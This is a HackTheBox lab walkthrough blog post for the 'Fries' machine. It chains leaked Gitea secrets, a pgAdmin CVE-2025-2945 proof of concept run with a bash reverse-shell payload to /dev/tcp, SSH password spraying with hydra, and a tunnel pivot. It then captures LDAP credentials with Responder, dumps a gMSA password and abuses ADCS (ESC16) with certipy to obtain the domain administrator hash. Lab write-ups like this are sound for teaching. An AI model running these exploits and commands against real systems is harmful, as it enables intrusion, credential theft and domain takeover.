---
title: "Hackthebox Fries Walkthrough"
description: "Hackthebox Fries Walkthrough"
date: 2026-12-15 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Fries,Walkthrough,Windows]
image :
    path : /assets/img/fries/banner.png
---

- Fries is a Hard Level Machine and a long chained Active Directory box . i start on a Gitea instance that leaks d.cooper creds and the postgres root password , use those to hit pgAdmin with CVE-2025-2945 for code execution in a container , and recover the svc password from an environment variable to ssh onto the web host . from there i pivot into the internal network , abuse the PWM self service app to point its ldap bind at my own responder and capture the svc_infra cleartext password , read the gMSA_CA_prod account password , and finally abuse my ManageCA rights to enable ESC16 and forge an administrator certificate to own the domain .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Fries]
└─$ nmap -sC -sV -p- 10.129.244.72 --min-rate=5000 -oN fries.nmap
PORT      STATE SERVICE       VERSION
22/tcp    open  ssh           OpenSSH 8.9p1 Ubuntu 3ubuntu0.13
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          nginx 1.18.0 (Ubuntu)
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: fries.htb)
443/tcp   open  ssl/http      nginx 1.18.0 (Ubuntu)
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
```

- this is a mixed box , a linux front facing web server plus a windows domain controller for `fries.htb` . i added the host and fuzzed vhosts , finding `pwm` , `code` and a db management panel .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Fries]
└─$ ffuf -u "http://fries.htb" -H "Host: FUZZ.fries.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 154
code                    [Status: 200, Size: 13592]
```

![](/assets/img/fries/20260111150007.png)

![](/assets/img/fries/20260111150026.png)

![](/assets/img/fries/20260111150102.png)

- `code.fries.htb` is a Gitea with dale cooper repository . the docker-compose and an .env committed in an older commit leaked the postgres root password , and the dev contact gave me d.cooper creds .

![](/assets/img/fries/20260111152428.png)

![](/assets/img/fries/20260111153320.png)

```
DATABASE_URL=postgresql://root:PsqLR00tpaSS11@172.18.0.3:5432/ps_db
d.cooper@fries.htb / D4LE11maan!!
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the db management panel is pgAdmin , which is vulnerable to CVE-2025-2945 ( a server side code execution in the query tool ) . i authenticated with d.cooper and used a public PoC with the postgres creds to get a shell inside the pgadmin container .

![](/assets/img/fries/20260111162318.png)

![](/assets/img/fries/20260111163255.png)

```
┌──(kali㉿kali)-[~/…/cve-2025-2945-poc]
└─$ python3 exp.py --target-url http://db-mgmt05.fries.htb --username d.cooper@fries.htb --password 'D4LE11maan!!' --db-user root --db-pass 'PsqLR00tpaSS11' --db-name ps_db --payload "__import__('os').system('bash -c \"bash -i >& /dev/tcp/10.10.14.54/4444 0>&1\"')"
[+] Successfully authenticated to pgAdmin
[+] Exploiting the target...
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Fries]
└─$ penelope -p 4444
[+] Got reverse shell from cb46692a4590~10.129.244.72-Linux-x86_64 😍️ Assigned SessionID <1>
cb46692a4590:/pgadmin4$ whoami
pgadmin
```

- the container environment held the pgAdmin default password . i sprayed it across the user list over ssh and it landed for the svc user on the web host .

```
cb46692a4590:/$ env
PGADMIN_DEFAULT_PASSWORD=Friesf00Ds2025!!
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Fries]
└─$ hydra -L user.txt -p 'Friesf00Ds2025!!' ssh://10.129.244.72
[22][ssh] host: 10.129.244.72   login: svc   password: Friesf00Ds2025!!
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/Fries]
└─$ ssh svc@10.129.244.72
svc@web:~$
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the web host sits on two internal networks , a docker net and the 192.168.100.0/24 that holds the domain controller . i dropped a ligolo agent and set up a tunnel so my box could reach the DC and the internal services .

```
svc@web:/tmp$ ./agent -connect 10.10.14.54:11601 -ignore-cert
INFO[0000] Connection established
```

![](/assets/img/fries/20260111172702.png)

- the PWM self service app runs in configuration mode and lets you set the ldap server url . i pointed its ldap bind at my machine running responder , and when it tried to bind it sent the svc_infra credentials in cleartext .

![](/assets/img/fries/20260111223056.png)

![](/assets/img/fries/20260111225841.png)

```
[LDAP] Cleartext Username : CN=svc_infra,CN=Users,DC=fries,DC=htb
[LDAP] Cleartext Password : m6tneOMAh5p0wQ0d
```

- svc_infra is allowed to read the password of a group managed service account , so i dumped the gMSA hash .

```
┌──(kali㉿kali)-[~/…/gMSADumper]
└─$ python3 gMSADumper.py -u 'svc_infra' -p 'm6tneOMAh5p0wQ0d' -d fries.htb
Users or groups who can read password for gMSA_CA_prod$:
 > svc_infra
gMSA_CA_prod$:::11f74c5f1731edb7a8441dd4bd28efe9
```

![](/assets/img/fries/20260111231305.png)

- certipy showed that gMSA_CA_prod has ManageCA rights on the CA . ESC7 was a dead end here , but those rights let me tamper with the CA policy : i enabled the SAN specification flag and added the security extension OID to the DisableExtensionList , which turns on ESC16 .

![](/assets/img/fries/20260111234605.png)

```
*Evil-WinRM* PS C:\Users\gMSA_CA_prod$\Documents> $newEditFlags = $currentEditFlags -bor 0x40000
*Evil-WinRM* PS ...> $configReader.SetConfigEntry($newEditFlags, "EditFlags", $policyPath)
*Evil-WinRM* PS ...> $configReader.SetConfigEntry("1.3.6.1.4.1.311.25.2", "DisableExtensionList", $policyPath)
*Evil-WinRM* PS ...> Restart-Service -Name CertSvc -Force
```

- with ESC16 live i requested a certificate for the administrator upn using the plain User template as svc_infra , then authenticated with it to pull the administrator NT hash .

```
┌──(kali㉿kali)-[~/…/gMSADumper]
└─$ certipy-ad req -u 'svc_infra@fries.htb' -p 'm6tneOMAh5p0wQ0d' -dc-ip 10.129.244.72 -target 'DC01.fries.htb' -ca 'fries-DC01-CA' -template 'User' -upn 'administrator@fries.htb' -sid 'S-1-5-21-858338346-3861030516-3975240472-500'
[*] Wrote certificate and private key to 'administrator.pfx'

┌──(kali㉿kali)-[~/…/gMSADumper]
└─$ certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.244.72
[*] Got hash for 'administrator@fries.htb': aad3b435b51404eeaad3b435b51404ee:a773cb05d79273299a684a23ede56748
```

- that hash let me log in as the domain administrator and read both flags .

```
┌──(kali㉿kali)-[~/…/gMSADumper]
└─$ evil-winrm -i 10.129.244.72 -u Administrator -H 'a773cb05d79273299a684a23ede56748'
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type user.txt
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
